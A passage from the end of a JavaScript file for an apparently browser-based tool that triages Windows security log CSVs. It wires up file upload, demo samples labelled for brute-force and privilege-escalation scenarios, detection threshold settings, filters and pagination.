      reader.onerror = () => showFileStatus('Could not read the selected file.', 'error');
      reader.readAsText(file);
    }
  });

  // Browse button trigger
  dom.browseBtn.addEventListener('click', () => dom.fileInput.click());

  // Drag and Drop
  dom.dropZone.addEventListener('dragover', e => {
    e.preventDefault();
    dom.dropZone.classList.add('dragover');
  });

  dom.dropZone.addEventListener('dragleave', () => {
    dom.dropZone.classList.remove('dragover');
  });

  dom.dropZone.addEventListener('drop', e => {
    e.preventDefault();
    dom.dropZone.classList.remove('dragover');
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      const file = e.dataTransfer.files[0];
      const reader = new FileReader();
      reader.onload = evt => processCsvText(evt.target.result, file.name);
      reader.onerror = () => showFileStatus('Failed to read the dropped file.', 'error');
      reader.readAsText(file);
    }
  });

  dom.dropZone.addEventListener('keydown', e => {
    if (e.key === 'Enter' || e.key === ' ') {
      e.preventDefault();
      dom.fileInput.click();
    }
  });

  // Sample Buttons (Direct embedded string load for 100% offline reliability)
  dom.sampleNormalBtn.addEventListener('click', () => {
    processCsvText(SAMPLE_NORMAL_CSV, 'Demo Sample: Normal Workstation Activity');
  });

  dom.sampleGuessingBtn.addEventListener('click', () => {
    processCsvText(SAMPLE_GUESSING_CSV, 'Demo Sample: Password Guessing Sequence');
  });

  dom.samplePersistenceBtn.addEventListener('click', () => {
    processCsvText(SAMPLE_PERSISTENCE_CSV, 'Demo Sample: Privilege Escalation (4720 -> 4732)');
  });

  dom.sampleMixedBtn.addEventListener('click', () => {
    processCsvText(SAMPLE_MIXED_CSV, 'Demo Sample: Mixed SOC Incident (Brute Force + Escalation + Log Clear)');
  });

  // Settings Controls
  dom.failedThresholdInput.addEventListener('input', e => {
    const val = parseInt(e.target.value, 10);
    dom.failedThresholdVal.textContent = `${val} attempts`;
    currentConfig.failedThreshold = val;
    recomputeTriage();
  });

  dom.adminGroupKeyword.addEventListener('change', e => {
    const raw = e.target.value;
    currentConfig.adminKeywords = raw
      .split(',')
      .map(k => k.trim().toLowerCase())
      .filter(k => k.length > 0);
    recomputeTriage();
  });

  dom.resetSettingsBtn.addEventListener('click', () => {
    currentConfig = { ...DEFAULT_CONFIG };
    dom.failedThresholdInput.value = DEFAULT_CONFIG.failedThreshold;
    dom.failedThresholdVal.textContent = `${DEFAULT_CONFIG.failedThreshold} attempts`;
    dom.adminGroupKeyword.value = 'Administrators, Domain Admins, Enterprise Admins, Remote Desktop Users';
    recomputeTriage();
  });

  // Filters & Search
  dom.filterSearch.addEventListener('input', applyFilters);
  dom.filterEventId.addEventListener('change', applyFilters);
  dom.filterAccount.addEventListener('change', applyFilters);
  dom.filterSeverity.addEventListener('change', applyFilters);

  dom.clearFiltersBtn.addEventListener('click', () => {
    dom.filterSearch.value = '';
    dom.filterEventId.value = 'ALL';
    dom.filterAccount.value = 'ALL';
    dom.filterSeverity.value = 'ALL';
    applyFilters();
  });

  // Pagination
  dom.pagePrevBtn.addEventListener('click', () => {
    if (currentPage > 1) {
      currentPage--;
      renderEventsTable();
    }
  });

  dom.pageNextBtn.addEventListener('click', () => {
    const totalPages = Math.ceil(filteredEvents.length / pageSize);
    if (currentPage < totalPages) {
      currentPage++;
      renderEventsTable();
    }
  });

  // Modal Close
  dom.modalCloseBtn.addEventListener('click', closeModal);
  dom.modalCloseActionBtn.addEventListener('click', closeModal);
  dom.modalBackdrop.addEventListener('click', closeModal);
  window.addEventListener('keydown', e => {
    if (e.key === 'Escape' && !dom.modal.classList.contains('hidden')) {
      closeModal();
    }
  });

})();
